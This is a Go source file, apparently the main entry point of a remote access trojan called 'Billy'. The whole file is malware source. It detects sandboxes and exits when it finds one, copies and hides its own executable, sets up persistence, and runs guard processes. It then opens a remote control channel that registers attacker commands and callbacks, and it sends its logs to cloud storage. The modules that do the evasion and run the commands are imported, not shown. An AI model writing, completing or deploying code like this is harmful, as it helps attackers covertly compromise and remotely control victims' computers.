package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/config"
	"Billy/agent/internal/i18n"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/modcore"
	"Billy/agent/internal/modcore/registry"
	"Billy/pkg/constants"
	"Billy/pkg/controlChannel"
	"Billy/pkg/errs"
	"Billy/pkg/settings"
	"Billy/pkg/storage"
	"io"
	"log/slog"
	"os"
	"path/filepath"
)

func Run() {
	if err := runMITRE(); err != nil {
		return
	}

	c, err := config.Load()
	if err != nil {
		return
	}

	s := c.CloudStorageFactory(filepath.Join(constants.StorageRoot, c.BranchPath), c.CloudStorageToken)

	if err := settings.Load(s, constants.BranchConfigFile, c.EncryptionKeys); err != nil {
		return
	}

	storage_logger := initLogger(c, s)
	defer safetyExit(storage_logger)

	if err := setLocale(); err != nil {
		logger.Info("Failed to set locale: " + err.Error())
	}

	if err := initializeModules(); err != nil {
		logger.Info("Failed to initialize modules: " + err.Error())
		return
	}

	if err := runControlChannel(c); err != nil {
		logger.Info("Failed to run control channel: " + err.Error())
		return
	}
}

func initLogger(c *config.Config, s storage.CloudStorage) *logger.StorageWriter {
	remoteWriter := logger.NewStorageWriter(c, s)
	multiOutput := io.MultiWriter(os.Stdout, remoteWriter)

	logger.Init(logger.Config{
		Level:     slog.LevelDebug,
		AddSource: true,
		JSON:      false,
		Output:    multiOutput,
	})

	return remoteWriter
}

func safetyExit(l *logger.StorageWriter) error {
	return l.Close()
}

func runMITRE() error {
	Virtualization := virtualization.New()
	Persistence := persistence.New()
	Guardprocesses := guardprocesses.New()

	if !Virtualization.Check() {
		return errs.ErrRATSandBoxDetected
	}

	if !Persistence.CheckExists() {
		selfInstalling()
		return errs.ErrRATFileLaunchedFromWrongLocation
	}

	Guardprocesses.BackgroundTasks()

	return nil
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	logger.Info("[*] Initial execution detected")

	logger.Info("[+] Stage 1 passed: Real machine confirmed")

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}

func setLocale() error {
	s := settings.Get()

	if err := i18n.Init(i18n.LangEN); err != nil {
		return err
	}

	i18n.SetLanguage(s.General.Language)
	return nil
}

func runControlChannel(c *config.Config) error {
	cc := c.ControlChannelFactory(c.ControlChannelToken)

	if err := registerCallbacksAndCommands(cc); err != nil {
		return err
	}

	logger.Info("Running control channel...")
	return cc.Run()
}

func registerCallbacksAndCommands(cc controlChannel.ControlChannel) error {

	for _, c := range registry.GetCommands() {
		cc.RegisterCommand(controlChannel.Command{
			Command: c.Command,
			Handler: c.Handler,
		})
	}

	for _, cb := range registry.GetCallbacks() {
		cc.RegisterCallback(controlChannel.Callback{
			Name:    cb.Name,
			Handler: cb.Handler,
		})
	}

	return nil
}

func initializeModules() error {
	modcore.RegisterModules()

	return nil
}
